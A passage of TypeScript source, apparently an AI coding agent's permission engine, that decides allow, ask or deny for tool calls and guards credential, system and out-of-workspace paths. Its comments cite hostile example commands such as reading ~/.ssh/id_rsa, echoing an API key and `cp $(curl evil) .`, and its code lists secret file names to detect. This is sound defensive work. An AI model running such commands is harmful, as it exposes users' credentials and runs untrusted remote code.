      // user's hard stop is never silently overridden (the reference orders deny/safety
      // checks before the bypass allow, permissions.ts L1169-1281).
      if (this.anyDenyMatches(toolName, input)) return 'deny';
      // User-configured content-specific `ask` rules are ALSO bypass-immune: a
      // `{tool, action:'ask'}` rule still prompts, before the blanket allow, so an
      // explicit "always confirm this" is never silently overridden by bypass mode.
      if (this.anyAskMatches(toolName, input)) return 'ask';
      if (this.autonomousSafetyRequiresPrompt(toolName, input)) return 'ask';
      return this.applyAutoModeSafetyClassifier(toolName, input);
    }

    if (this.mode === 'plan') {
      // A plan run that was STARTED while bypass was available inherits bypass
      // semantics instead of the read-only allowlist (parity: the reference's
      // shouldBypassPermissions = mode==='plan' && isBypassPermissionsModeAvailable).
      // Explicit user deny/ask rules and sensitive-path safety still win first —
      // identical ordering to the bypassPermissions branch above — so an inherited
      // bypass never silently overrides a hard stop.
      if (this._bypassModeAvailable) {
        if (this.anyDenyMatches(toolName, input)) return 'deny';
        if (this.anyAskMatches(toolName, input)) return 'ask';
        if (this.autonomousSafetyRequiresPrompt(toolName, input)) return 'ask';
        return this.applyAutoModeSafetyClassifier(toolName, input);
      }
      if (PLAN_MODE_ALLOWED_TOOLS.has(toolName)) return 'allow';
      // The plan file is the one file plan mode lets the model write (setPlanFile).
      // An explicit user deny rule still wins.
      if (toolName === 'file_edit' && typeof input.file_path === 'string' && this.isPlanFile(input.file_path, process.cwd())) {
        return this.anyDenyMatches(toolName, input) ? 'deny' : 'allow';
      }
      // Auto-mode-during-plan (reconciled from the `useAutoModeDuringPlan` setting by
      // transitionPlanAutoMode): instead of hard-denying every non-read-only tool, the
      // call is SCREENED by the auto-mode classifier — screened autonomy while planning
      // — so a safe action can proceed without leaving plan mode. Ordering mirrors the
      // `auto` branch: explicit user deny/ask rules win, then sensitive-path safety,
      // then the static screen, then the injected classifier. Dangerous code-exec
      // `allow` rules were already stripped on activation so a prefix-rule grant cannot
      // bypass the screen. Parity: the reference's auto mode active during plan.
      if (this._autoModeActiveDuringPlan) {
        if (this.anyDenyMatches(toolName, input, /* skipParamPattern */ true)) return 'deny';
        if (this.anyAskMatches(toolName, input)) return 'ask';
        if (this.autonomousSafetyRequiresPrompt(toolName, input)) return 'ask';
        const screened = screenAutoModeToolCall(toolName, input).decision;
        if (screened !== 'allow') return screened;
        return this.applyAutoModeSafetyClassifier(toolName, input);
      }
      return 'deny';
    }

    // acceptEdits: auto-allow file-mutating tools and safe bash
    if (this.mode === 'acceptEdits') {
      if (ACCEPT_EDITS_EDIT_TOOLS.has(toolName)) {
        const filePath = (input.file_path || input.path || '') as string;
        // Not auto-accepted: build-config files (a supply-chain vector), the agent's
        // OWN config/settings/IDE/git dirs (a self-reconfig / prompt-injection
        // vector), and path-canonicalization tricks (ADS, 8.3 short name, trailing
        // dot, UNC, triple-dot, DOS device) that could sneak past those basename
        // guards. They go through the rules below exactly as in ask mode, so they
        // prompt unless the user allowed that file ("Allow always").
        const needsReview = filePath !== '' &&
          (isBuildConfigFile(filePath) || isAgentConfigPath(filePath) || hasSuspiciousPathPattern(filePath));
        if (!needsReview) return 'allow';
      }
      // A compound TOCTOU shape (archive-before-git, symlink, or cwd-desync) must
      // never be silently auto-allowed even when its segments individually classify
      // 'safe' / edit-adjacent — a `cd ~/.ssh && cat id_rsa` reads 'safe' (cat) but
      // resolves the relative operand against the just-entered secret dir. Skip the
      // acceptEdits early-allow for those and fall through to the shared toctou guard
      // below, which forces an explicit ask.
      // A bash write into a sensitive config location (`echo x >> ~/.bashrc`,
      // `sed -i … .vscode/settings.json`) asks, exactly like file_edit of the same
      // path does above, unless the user allowed that location for the session.
      if (toolName === 'bash' && typeof input.command === 'string' &&
          bashToctouEscalation(input.command) === null &&
          !this.sensitiveConfigWriteRequiresPrompt(toolName, input)) {
        const classification = classifyBashCommandFn(input.command);
        if (classification === 'safe') return 'allow';
        // acceptEdits also auto-allows benign edit-adjacent filesystem mutations
        // (mkdir/touch/cp/sed; mv and deletions keep their prompt) — and
        // their PowerShell counterpart (Set-Content/Add-Content/Clear-Content and
        // aliases — the reference's ACCEPT_EDITS_ALLOWED_CMDLETS, minus remove-item which
        // AMI keeps gated) — but only when the command is not destructive
        // (rm/rmdir/Remove-Item stay gated) and does not touch a credential or
        // system path (those keep their explicit prompt).
        if (classification !== 'destructive' &&
            (isAcceptEditsFilesystemMutation(input.command) ||
             isAcceptEditsPowerShellWrite(input.command)) &&
            !commandTargetsCredentialPath(input.command) &&
            !commandTargetsSystemDir(input.command)) {
          return 'allow';
        }
      }
    }

    // Check if this exact invocation was already denied
    const key = denialKey(toolName, input);
    if (this.deniedCommands.has(key)) return 'deny';

    // Determine if this is a destructive tool call (used to guard allow rules
    // from auto-approving irreversible operations via wildcards). Covers a
    // destructive bash command AND any tool whose injected isDestructive resolver
    // flags this input (parity: the reference's generic Tool.isDestructive(input)).
    // In acceptEdits an explicit allow rule keeps its meaning for the command it names, but a bash command whose
    // substitution makes it destructive is not that command: `cat *` must not approve `cat $(rm x)`.
    const isDestructiveToolCall = (this.mode === 'ask' ||
      (this.mode === 'acceptEdits' && toolName === 'bash' && typeof input.command === 'string' &&
        hasCommandSubstitution(input.command))) &&
      this.isDestructiveToolUse(toolName, input);

    // Code-execution allow-rule downgrade: a matched over-broad interpreter /
    // package-runner / shell allow rule (e.g. Bash(python:*), Bash(npx:*),
    // Bash(bash:*)) grants arbitrary code execution, bypassing the command
    // classifier. Unlike isDestructiveBash (which keys off the COMMAND's
    // classification and fires only in 'ask'), this keys off the matched RULE's
    // shape and fires in BOTH rule-evaluated modes ('ask' and 'acceptEdits'), so
    // such a rule is downgraded to an explicit prompt instead of silently
    // auto-approving arbitrary code. Mirrors the reference's dangerous-permission strip.
    const codeExecDowngradeMode = (this.mode === 'ask' || this.mode === 'acceptEdits') &&
      toolName === 'bash' && typeof input.command === 'string';

    // Credential/secret access always confirms in rule-evaluated modes (ask and
    // acceptEdits), even under a wildcard allow — unless there is an explicit
    // deny rule (which must still win below).
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        toolName === 'bash' && typeof input.command === 'string' &&
        commandTargetsCredentialPath(input.command) && !this.hasExplicitDeny(toolName, input)) {
      return 'ask';
    }
    // System directory write guard — commands that write to /etc, /usr, /boot,
    // etc. always require explicit approval, even under a wildcard allow rule.
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        toolName === 'bash' && typeof input.command === 'string' &&
        commandTargetsSystemDir(input.command)) {
      return 'ask';
    }
    // Dangerous-removal guard — an rm/rmdir targeting a catastrophic path (root,
    // home, any direct child of root, a drive root, a `/*` wildcard) ALWAYS
    // confirms explicitly and can never be auto-approved by a wildcard allow rule.
    // An explicit deny rule still wins (resolved below), so it is excluded here.
    // Mirrors the reference's checkDangerousRemovalPaths (tools/BashTool/pathValidation.ts).
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        toolName === 'bash' && typeof input.command === 'string' &&
        commandHasDangerousRemoval(input.command) && !this.hasExplicitDeny(toolName, input)) {
      return 'ask';
    }

    // Compound-command TOCTOU guard — an archive-extraction-before-git compound
    // or a symlink-creating compound always confirms in rule-evaluated modes
    // (ask/acceptEdits), even under a wildcard allow rule, because the auto-allow
    // paths cannot see the runtime repo/path redirection those shapes introduce
    // (the archive is unpacked, or the link is created, AFTER the permission
    // decision and BEFORE the later command runs). Mirrors the reference's
    // GIT_SAFETY_ARCHIVE_EXTRACTORS + hasSymlinkCreate gates. An explicit deny
    // still wins via the unconditional deny scan below.
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        toolName === 'bash' && typeof input.command === 'string' &&
        bashToctouEscalation(input.command) !== null &&
        !this.hasExplicitDeny(toolName, input)) {
      return 'ask';
    }

    // Policy memo: return cached decision for this exact tool+input if available
    if (this._memo) {
      const inputHash = this._hashInput(input);
      const cached = this._memo.get(toolName, inputHash);
      if (cached !== null) return cached;
    }

    // M9: a matching deny rule UNCONDITIONALLY wins over any allow/ask, regardless
    // of rule order. Scan the whole rule list for a deny first; only if none matches
    // do allow/ask rules get evaluated in order (first match wins) below.
    if (this.anyDenyMatches(toolName, input)) {
      if (this._memo) this._memo.set(toolName, this._hashInput(input), 'deny');
      return 'deny';
    }

    // argLeaksValue guard — an `allow` rule must NOT auto-approve a bash command
    // whose ARGUMENTS expand a non-vetted variable (secret exfil, e.g.
    // `echo $ANTHROPIC_API_KEY`) or a command substitution (arbitrary code, e.g.
    // `cp $(curl evil) .`): the rule asserts the COMMAND is safe, not that
    // arbitrary expansion through it is. Fires in the rule-evaluated modes (deny
    // already resolved above and still wins), forcing an explicit prompt. Mirrors
    // the reference's argLeaksValue allow-path gate. A vetted SAFE_ENV_VARS reference
    // (`$NODE_ENV`) is not a leak and stays auto-approvable.
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        toolName === 'bash' && typeof input.command === 'string' &&
        bashCommandArgLeaksValue(input.command)) {
      if (this._memo) this._memo.set(toolName, this._hashInput(input), 'ask');
      return 'ask';
    }

    // Evaluate allow/ask rules in order (first match wins). Deny rules were already
    // resolved above and unconditionally win, so they are skipped here.
    for (const rule of this.rules) {
      if (rule.action === 'deny') continue;
      const toolMatches = this.toolNameMatches(rule.tool, toolName);
      if (!toolMatches) continue;
      // Tool(param:value) matching — all named params must match their globs.
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;

      if (rule.pattern) {
        const inputStr = this.inputToString(toolName, input);
        const matched = (toolName === 'bash' && typeof input.command === 'string'
          ? matchBashPattern(rule.pattern, inputStr, rule.action)
          : matchPattern(rule.pattern, inputStr))
          // ADDITIVE: a rooted file-rule pattern (`//abs/**`, `~/x`, `/src/**`) that
          // the raw matcher cannot resolve still matches its named file per-root.
          || this.matchFilePathRuleWithRoot(rule, toolName, input);
        if (matched) {
          const effective = (rule.action === 'allow' &&
            (isDestructiveToolCall || (codeExecDowngradeMode && this.isDangerousCodeExecAllow(rule)))) ? 'ask' : rule.action;
          if (this._memo) this._memo.set(toolName, this._hashInput(input), effective);
          return effective;
        }
      } else {
        // No pattern -- rule applies to the whole tool (param match already gated above).
        // A content-less (tool-wide) rule is NOT a code-exec prefix, so only the
        // destructive-command downgrade applies here.
        const effective = (rule.action === 'allow' && isDestructiveToolCall) ? 'ask' : rule.action;
        if (this._memo) this._memo.set(toolName, this._hashInput(input), effective);
        return effective;
      }
    }

    // Default: 'ask' mode means non-read-only tools require a prompt
    if (this._memo) this._memo.set(toolName, this._hashInput(input), 'ask');
    return 'ask';
  }

  /**
   * Like {@link check} but also returns a STRUCTURED reason explaining the verdict,
   * so a UI can tell the user WHY approval is required (or why it was denied)
   * instead of a bare "needs approval". Reuses check() for the decision (single
   * source of truth — no parallel decision path) and derives the reason from the
   * same guard predicates. `reason`/`message` are undefined for an `allow`.
   */
  async checkWithReason(
    toolName: string,
    input: Record<string, unknown>,
  ): Promise<{
    decision: 'allow' | 'deny' | 'ask';
    reason?: PermissionDecisionReason;
    message?: string;
    /**
     * Pre-baked "always allow X" rule candidates ({@link buildPermissionSuggestions})
     * a prompt can offer for one-click acceptance (the reference's
     * `permissionResult.suggestions`). Omitted when nothing safe can be suggested.
     */
    suggestions?: PermissionUpdate[];
    /**
     * A hard, turn-aborting denial: when set the whole agentic turn should be
     * interrupted, not just the single tool call blocked. Set for `hardline`
     * (blocked-command) denials. Mirrors the reference's deny-branch `interrupt` flag
     * (PermissionResultSchema). Omitted otherwise.
     */
    interrupt?: boolean;
    /**
     * For a COMPOUND bash command (`a && b | c`) that did not auto-allow, the
     * per-segment verdict map: each pipe/`&&`/`;` segment evaluated INDEPENDENTLY
     * through {@link check} so a prompt/executor can show WHICH specific segment
     * forced the ask/deny instead of collapsing the whole chain to one verdict.
     * The aggregate `decision` above stays authoritative (deny-wins); this map is
     * purely additive diagnostics. Omitted for single (non-compound) commands,
     * non-bash tools, and the auto-allow fast path. Mirrors the reference's
     * BashPermissionRequest `subcommandResults: Map<string, PermissionResult>`
     * (tools/BashTool/bashCommandHelpers.ts L84-156).
     */
    subcommandResults?: Record<string, 'allow' | 'deny' | 'ask'>;
    /**
     * The EXACT path that tripped the gate, when the ask/deny was triggered by a
     * specific filesystem target (an out-of-workspace path, or a file-tool's
     * `file_path`/`path`). Lets a prompt/denial name the offending path ("… for
     * /etc/hosts") instead of only the whole tool call. Mirrors the reference's
     * `PermissionAskDecision.blockedPath` / `PermissionResult.blockedPath`
     * (types/permissions.ts L196-266). Omitted when no single path is at fault
     * (e.g. a mode-wide prompt, a bash-rule deny) and always omitted on `allow`.
     */
    blockedPath?: string;
  }> {
    const decision = await this.check(toolName, input);
    if (decision === 'allow') return { decision };
    const reason = this.deriveDecisionReason(toolName, input, decision);
    const suggestions = buildPermissionSuggestions(toolName, input);
    const subcommandResults = await this.evaluateCompoundSubcommands(toolName, input);
    const blockedPath = this.deriveBlockedPath(toolName, input, reason);
    return {
      decision,
      reason,
      message: createPermissionRequestMessage(reason, permissionPromptToolType(toolName)),
      ...(suggestions.length > 0 ? { suggestions } : {}),
      ...(decision === 'deny' && reason.type === 'hardline' ? { interrupt: true } : {}),
      ...(subcommandResults ? { subcommandResults } : {}),
      ...(blockedPath ? { blockedPath } : {}),
    };
  }

  /**
   * The specific filesystem path a non-allow verdict is about, or `undefined`
   * when the verdict is not path-specific. Prefers the structured `workingDir`
   * reason's offending path; otherwise falls back to a file tool's own
   * `file_path`/`path` input. Pure read — never mutates. Parity with the reference's
   * `blockedPath`, surfaced so a prompt/denial can name the exact path.
   */
  private deriveBlockedPath(
    toolName: string,
    input: Record<string, unknown>,
    reason: PermissionDecisionReason,
  ): string | undefined {
    if (reason.type === 'workingDir') return reason.path;
    const filePath = input.file_path ?? input.path;
    return typeof filePath === 'string' && filePath.length > 0 ? filePath : undefined;
  }

  /**
   * Structured, machine-readable reason WHY a tool call was AUTO-ALLOWED — the
   * introspection counterpart to {@link deriveDecisionReason} (which only explains
   * ask/deny). Call AFTER {@link check}/{@link checkWithReason} returned `allow`.
   * Attribution mirrors {@link check}'s own precedence — the only two ways AMI ever
   * auto-approves a call:
   *  1. a standing `allow` RULE matched → `{ type:'rule', action:'allow', ruleValue }`
   *     (reuses {@link matchedAllowRule}, the single rule-provenance source);
   *  2. otherwise the active permission MODE granted it (bypassPermissions / auto-allow /
   *     acceptEdits / plan read-only) → `{ type:'mode', mode }` — parity with the reference's
   *     auto-allow `decisionReason: { type:'mode', mode:'acceptEdits' }` (PowerShellTool
   *     modeValidation.ts L396-403). (The default `ask` mode never auto-allows a rule-less
   *     call, so there is no third, classifier-only arm to attribute.)
   * So an audit/introspection layer can record the BASIS of an auto-approval
   * (explicit rule vs permission mode), which a bare `'allow'` loses.
   */
  explainAllow(toolName: string, input: Record<string, unknown>): PermissionDecisionReason {
    const ruleLabel = this.matchedAllowRule(toolName, input);
    if (ruleLabel) return { type: 'rule', action: 'allow', ruleValue: ruleLabel };
    return { type: 'mode', mode: this.mode };
  }

  /**
   * Evaluate EACH segment of a compound bash command independently through
   * {@link check}, returning a `{ segment: verdict }` map — the data a UI/executor
   * needs to attribute a compound command's ask/deny to the exact offending
   * segment (parity: the reference's per-segment `subcommandResults`, deny-wins
   * aggregation). Returns `undefined` for a non-bash tool, a non-string command,
   * or a single (non-compound) command — cases with nothing to disambiguate.
   * Segments are de-duplicated (a repeated segment is evaluated once).
   */
  private async evaluateCompoundSubcommands(
    toolName: string,
    input: Record<string, unknown>,
  ): Promise<Record<string, 'allow' | 'deny' | 'ask'> | undefined> {
    if (toolName !== 'bash' || typeof input.command !== 'string') return undefined;
    const segments = splitCompoundCommand(input.command);
    if (segments.length <= 1) return undefined;
    const results: Record<string, 'allow' | 'deny' | 'ask'> = {};
    for (const segment of segments) {
      if (segment in results) continue;
      results[segment] = await this.check('bash', { ...input, command: segment });
    }
    return results;
  }

  /** Best-effort attribution of a deny/ask verdict to a structured reason. */
  private deriveDecisionReason(
    toolName: string,
    input: Record<string, unknown>,
    decision: 'deny' | 'ask',
  ): PermissionDecisionReason {
    // The verdict came from the injected auto-mode safety classifier (check() set the
    // carry-slot on its downgrade): attribute it to the classifier so the prompt /
    // denial message explains WHY, and consume the slot so it never leaks to a later
    // non-classifier verdict. Only set on a classifier-driven downgrade, so its mere
    // presence is authoritative here.
    const classifierReason = this._pendingClassifierReason;
    this._pendingClassifierReason = undefined;
    if (classifierReason !== undefined) {
      return { type: 'classifier', ...(classifierReason ? { reason: classifierReason } : {}) };
    }
    const command = typeof input.command === 'string' ? input.command : undefined;
    if (toolName === 'bash' && command) {
      const hardline = detectHardlineCommand(command);
      if (hardline.blocked) return { type: 'hardline', description: hardline.description as string };
    }
    // Sandbox opt-out: a bash call that set `dangerouslyDisableSandbox` is gated
    // because it wants to run UNSANDBOXED, not because of the mode — attribute the
    // ask to `sandboxOverride` so the prompt explains it needs to bypass the sandbox
    // (parity with the reference's sandboxOverride decisionReason). Only on an `ask`; a
    // deny-all deny stays attributed to the mode below.
    if (decision === 'ask' && toolName === 'bash' && coerceBool(input.dangerouslyDisableSandbox)) {
      return { type: 'sandboxOverride' };
    }
    // An explicit matching rule.
    for (const rule of this.rules) {
      if (!this.toolNameMatches(rule.tool, toolName)) continue;
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;
      const matches = rule.pattern
        ? ((toolName === 'bash' && command
            ? matchBashPattern(rule.pattern, command, rule.action)
            : matchPattern(rule.pattern, this.inputToString(toolName, input)))
            // Attribute a verdict produced by the rooted file-rule resolution (above)
            // to the rule that matched, so the reason is not left unattributed.
            || this.matchFilePathRuleWithRoot(rule, toolName, input))
        : true;
      if (matches && (rule.action === decision)) {
        return {
          type: 'rule',
          action: rule.action,
          ruleValue: rule.pattern ? `${rule.tool}(${rule.pattern})` : rule.tool,
          source: rule.reason,
          // Machine-readable provenance so a managed (policySettings) rule can
          // suppress the "update your rules" remediation hint downstream.
          ...(rule.source ? { ruleSource: rule.source } : {}),
        };
      }
    }
    // Safety checks (credential / system-dir / suspicious-path / config files).
    if (toolName === 'bash' && command) {
      if (commandTargetsCredentialPath(command)) {
        return { type: 'safetyCheck', check: 'credential', message: 'Command accesses a credential/secret path and requires approval' };
      }
      if (commandTargetsSystemDir(command)) {
        return { type: 'safetyCheck', check: 'systemDir', message: 'Command writes to a system directory and requires approval' };
      }
      if (classifyBashCommandFn(command) === 'destructive') {
        // Surface the SPECIFIC human-readable warning (parity with the reference's
        // getDestructiveCommandWarning) when the command matches a known signature,
        // so the prompt says WHY it is destructive; else a generic line.
        const warning = getDestructiveCommandWarning(command);
        return {
          type: 'safetyCheck', check: 'destructive',
          message: warning ? `${warning} — approval required` : 'Command is destructive and requires approval',
        };
      }
      const toctou = bashToctouEscalation(command);
      if (toctou !== null) {
        return { type: 'safetyCheck', check: 'toctou', message: `Command requires approval: ${toctou}` };
      }
      // argLeaksValue: the ask verdict came from an allow rule being withheld
      // because an argument expands a non-vetted variable / command substitution.
      if (decision === 'ask' && (this.mode === 'ask' || this.mode === 'acceptEdits') &&
          bashCommandArgLeaksValue(command)) {
        return {
          type: 'safetyCheck', check: 'argLeak',
          message: 'Command expands a variable or command substitution its allow rule did not vet and requires approval',
        };
      }
      // Code-execution allow-rule downgrade: the ask verdict came from a matched
      // over-broad interpreter / package-runner / shell allow rule, not the mode.
      if (decision === 'ask' && (this.mode === 'ask' || this.mode === 'acceptEdits')) {
        const codeExecRule = this.matchingCodeExecAllowRule(input, command);
        if (codeExecRule) {
          return {
            type: 'safetyCheck', check: 'codeExec',
            message: `Allow rule "${codeExecRule.tool}(${codeExecRule.pattern})" grants arbitrary code execution and requires approval`,
          };
        }
      }
    }
    // Generic destructive-tool downgrade: a non-bash tool whose isDestructive
    // resolver flagged this input had its matched `allow` rule downgraded to an
    // `ask` in {@link check}. Attribute that prompt to the destructive safetyCheck
    // (same reason code as a destructive bash command) rather than the bare mode.
    if (decision === 'ask' && this.mode === 'ask' && toolName !== 'bash' &&
        this.toolDestructiveResolver?.(toolName, input) === true) {
      return { type: 'safetyCheck', check: 'destructive', message: 'Tool call is destructive and requires approval' };
    }
    const filePath = (input.file_path || input.path) as string | undefined;
    if (filePath) {
      if (isBuildConfigFile(filePath)) return { type: 'safetyCheck', check: 'buildConfig', message: 'Edit targets a build/CI config file and requires approval' };
      if (isAgentConfigPath(filePath)) return { type: 'safetyCheck', check: 'agentConfig', message: "Edit targets the agent's own config and requires approval" };
      if (hasSuspiciousPathPattern(filePath)) return { type: 'safetyCheck', check: 'suspiciousPath', message: 'Path uses a canonicalization-bypass pattern and requires approval' };
      // Out-of-workspace target: the path is outside the launch cwd and every
      // user-granted read root, so it needs explicit consent regardless of the
      // mode — attribute the ask to `workingDir` (parity with the reference's workingDir
      // decisionReason) so the prompt can explain WHERE the boundary is and offer
      // /add-dir, instead of a generic "mode requires approval".
      if (decision === 'ask' && this.classifyReadAccess(filePath, process.cwd()) === 'prompt') {
        return {
          type: 'workingDir',
          path: filePath,
          reason: `"${filePath}" is outside the workspace and requires approval to access`,
        };
      }
    }
    // Fall back to the mode.
    return { type: 'mode', mode: this.mode };
  }

  // -------------------------------------------------------------------------
  // Per-tool deny rules
  // -------------------------------------------------------------------------

  /**
   * Check deny rules for a specific tool and input combination.
   * Returns denied: true if any deny rule with a matching pattern fires.
   */
  checkDenyRules(toolName: string, input: string): DenyCheckResult {
    for (const rule of this.rules) {
      // paramPattern rules match structured named params, which this string-only
      // check cannot evaluate — skip them (they are enforced by check()).
      if (rule.paramPattern) continue;
      if (rule.action === 'deny' && this.toolNameMatches(rule.tool, toolName)) {
        if (!rule.pattern) {
          return { denied: true, reason: rule.reason || `Denied by rule for ${rule.tool}` };
        }
        const matched = toolName === 'bash'
          ? matchBashPattern(rule.pattern, input, 'deny')
          : matchPattern(rule.pattern, input);
        if (matched) {
          return { denied: true, reason: rule.reason || `Denied by rule for ${rule.tool}` };
        }
      }
    }
    return { denied: false };
  }

  // -------------------------------------------------------------------------
  // Bash command classification
  // -------------------------------------------------------------------------

  classifyBashCommand(command: string): BashClassification {
    return classifyBashCommandFn(command);
  }


  // -------------------------------------------------------------------------
  // Path safety
  // -------------------------------------------------------------------------

  /**
   * Check whether a file path is safe to operate on.
   *
   * Allowed:
   *   - Paths within the working directory
   *   - Paths within the user's home directory
   *
   * Denied:
   *   - System directories (/etc, /usr, /bin, /var, /sys, /proc, etc.)
   *   - Paths containing ".." segments that escape cwd
   */
  /**
   * Resolve a path for permission checks: expand ~, make absolute against cwd, and
   * resolve symlinks (so an in-cwd symlink pointing at /etc or a sibling dir cannot
   * smuggle access past the prefix check). A not-yet-existing path (a write target)
   * keeps its normalized form.
   */
  private resolveForCheck(filePath: string, cwd: string): string {
    const expanded = expandPath(filePath, cwd);
    // Special-file guard BEFORE realpath: lstat the target and bail for FIFOs,
    // sockets, and char/block devices. fs.realpathSync can block indefinitely on a
    // FIFO waiting for a writer (an unbounded hang with no timeout), so a special
    // file is never realpath-resolved — its expanded (NFC) form is returned as-is.
    // A non-existent path (ENOENT) or unreadable parent falls through to realpathNFC,
    // which tolerates it (write targets keep their expanded form). Mirrors the reference's
    // safeResolvePath special-file screen (utils/fsOperations.ts L148-161).
    try {
      const st = fs.lstatSync(expanded);
      if (st.isFIFO() || st.isSocket() || st.isCharacterDevice() || st.isBlockDevice()) {
        return expanded.normalize('NFC');
      }
    } catch {
      // not-yet-existing / unreadable — realpathNFC handles it below
    }
    // Canonicalize to the real location and re-apply NFC normalization: on an
    // NFD-storing filesystem fs.realpathSync returns the decomposed on-disk
    // spelling, which would not byte-match an NFC cwd/rule. A not-yet-existing
    // write target keeps its already-NFC expanded form. Shared helper so the
    // single realpath+NFC rule is not re-implemented per call site.
    return realpathNFC(expanded);
  }

  /**
   * FORBIDDEN paths are never readable by the agent — even inside the workspace, even in
   * a granted root, even with explicit user consent: credential/secret files and system
   * directories. Mirrors the credential write-guard so reads are no narrower than writes
   * (.aws/credentials, .git-credentials, .kube/config, .ssh keys, .env, .pem/.key, /etc…).
   */
  private isForbiddenReadPath(resolved: string, cwd?: string): boolean {
    if (isCredentialPath(resolved)) return true;
    const basename = path.basename(resolved).toLowerCase();
    const sensitiveNames = ['.env', 'id_rsa', 'id_ed25519', 'id_ecdsa', 'id_dsa'];
    const sensitiveExts = ['.pem', '.key', '.p12', '.pfx', '.keystore'];
    const sensitivePatterns = [/^\.env$/, /^\.env\.local$/, /^\.env\.production$/,
      /^credentials\.json$/, /^secrets\.ya?ml$/, /^\.netrc$/];
    if (sensitiveNames.some(s => basename === s) ||
        sensitiveExts.some(e => basename.endsWith(e)) ||
        sensitivePatterns.some(p => p.test(basename))) {
      return true;
    }
    // Case-fold the directory-prefix comparison on case-insensitive filesystems so
    // a `/USR/bin` or `/Etc/passwd` reference cannot evade the system-dir guard
    // (gap U003). On Linux this is a no-op.
    const fResolved = normalizeCaseForComparison(resolved);
    const lower = fResolved.toLowerCase();
    if (SECRET_SYSTEM_READ_PATTERNS.some(re => re.test(lower))) return true;
    for (const sysDir of SYSTEM_DIRECTORIES) {
      const fSysDir = normalizeCaseForComparison(sysDir);
      if (fResolved === fSysDir || fResolved.startsWith(fSysDir + path.sep)) {
        // A single file under a readable system directory is an ordinary out-of-workspace read. A directory or a
        // glob there stays refused: a recursive search or a pattern would sweep up the secret files next to it.
        if (fResolved !== fSysDir && READABLE_SYSTEM_DIRECTORIES.includes(sysDir) && isSingleExistingFileOrPlain(resolved)) continue;
        if (cwd !== undefined && this.isInProjectUnder(sysDir, resolved, cwd)) continue;
        return true;
      }
    }
    return false;
  }

  /**
   * Whether `resolved` belongs to a project that itself lives below `sysDir` (/var/www/app, /opt/app,
   * a macOS temporary directory under /var/folders, a mounted drive). The system-folder rule does not
   * apply to the user's own project; kernel and boot folders stay refused, as do credential files.
   */
  private isInProjectUnder(sysDir: string, resolved: string, cwd: string): boolean {
    if (['/proc', '/sys', '/dev', '/boot'].includes(sysDir)) return false;
    const project = normalizeCaseForComparison(cwd.replace(/^\/private(?=\/var\/)/, ''));
    return project.startsWith(normalizeCaseForComparison(sysDir) + path.sep) && this.isWithinWorkspace(resolved, cwd);
  }

  /**
   * FORBIDDEN at ANY symlink hop: expand `filePath`, walk the FULL symlink chain
   * ({@link getPathsForPermissionCheck}) and return true if the original path, ANY
   * intermediate target, OR the final resolved path is a forbidden read path. This
   * closes the symlink-chain escape where only the final realpath is inspected —
   * e.g. `top → dir/id_rsa → dir/plain.txt`: the final `plain.txt` is innocuous but
   * the intermediate `id_rsa` hop is a credential path the deny must still catch.
   * Mirrors the reference's getPathsForPermissionCheck "match at any hop" semantics.
   */
  private isForbiddenAtAnyHop(filePath: string, cwd: string, precomputedHops?: readonly string[]): boolean {
    const expanded = expandPath(filePath, cwd);
    for (const hop of getPathsForPermissionCheck(expanded, 40, precomputedHops)) {
      if (this.isForbiddenReadPath(hop, cwd)) return true;
    }
    return false;
  }

  /**
   * The canonical hop list for an input path when it needs NO symlink resolution —
   * i.e. the NFC realpath (`resolved`) is byte-equal to the plain NFC-expanded form.
   * In that case the symlink-hop walk is trivially `[resolved]`, so returning it
   * lets {@link isForbiddenAtAnyHop} skip the lstat/readlink chain (parity: the reference's
   * precomputedPathsToCheck canonical fast-path). Returns `undefined` when the path
   * DID resolve through a symlink / `..` collapse, so the caller falls back to the
   * full hop walk that still inspects every intermediate target.
   */
  private canonicalHopFastPath(filePath: string, cwd: string, resolved: string): readonly string[] | undefined {
    return resolved === expandPath(filePath, cwd).normalize('NFC') ? [resolved] : undefined;
  }

  /**
   * WORKSPACE containment: a resolved path is inside the workspace iff it is under the
   * launch cwd OR under a user-granted read root (registerAllowedRoot). This is the
   * boundary that confines the agent to where it was started — sibling, parent, and
   * other-$HOME paths are NOT inside unless the user explicitly granted them.
   */
  private isWithinWorkspace(resolved: string, cwd: string): boolean {
    // Strip trailing separators so a cwd/root passed as "/ws/" doesn't become "/ws//"
    // (path.normalize preserves a trailing slash), which would break the prefix match.
    // Case-fold on case-insensitive filesystems (gap U003): on macOS/Windows a
    // differently-cased-but-identical path (cwd `/Users/foo/Project`, resolved
    // `/users/foo/project/file`) names the same file and must count as contained;
    // a raw case-sensitive prefix test would wrongly treat it as outside. On Linux
    // this is a no-op (distinct casings = distinct files).
    // NFC-normalize before case-folding so an NFD-spelled cwd/root compares equal
    // to the NFC-canonicalized `resolved` candidate (resolveForCheck -> realpathNFC);
    // keeps the containment boundary Unicode-canonical on both sides.
    // macOS /private symlink-equivalence: /private/var→/var, /private/tmp→/tmp.
    // Lexical (not realpath) so it also folds a NON-EXISTENT write target, whose
    // real path cannot be resolved. Applied to both sides before case/NFC folding.
    // Mirrors the reference's pathInWorkingPath private-prefix normalization. On Linux the
    // prefixes never occur, so this is a no-op.
    const foldPrivate = (p: string) =>
      p.replace(/^\/private\/var\//, '/var/').replace(/^\/private\/tmp(\/|$)/, '/tmp$1');
    const strip = (p: string) =>
      normalizeCaseForComparison(foldPrivate(p.replace(/[/\\]+$/, '') || p).normalize('NFC'));
    const r = strip(resolved);
    const contains = (base: string): boolean => r === base || r.startsWith(base + path.sep);
    // A workspace base (cwd or a granted root) matches both in its NORMALIZED form
    // and its REALPATH-resolved form, so a launch cwd / root that is itself a
    // symlink (e.g. process.env.PWD symlinked to the real cwd) still contains the
    // realpath-canonicalized candidate `resolved`. realpath is wrapped in try/catch
    // for a not-yet-existing base. Mirrors the reference's symlinked-PWD working-dir
    // registration (permissionSetup.ts isSymlinkTo). This only ADDS matches — it
    // never widens past the real directory tree, so it cannot cause a false allow.
    for (const base of [path.normalize(cwd), ...this.allowedReadRoots.keys()]) {
      if (contains(strip(base))) return true;
      // Session-stable: a base's canonical realpath is memoized so repeated checks
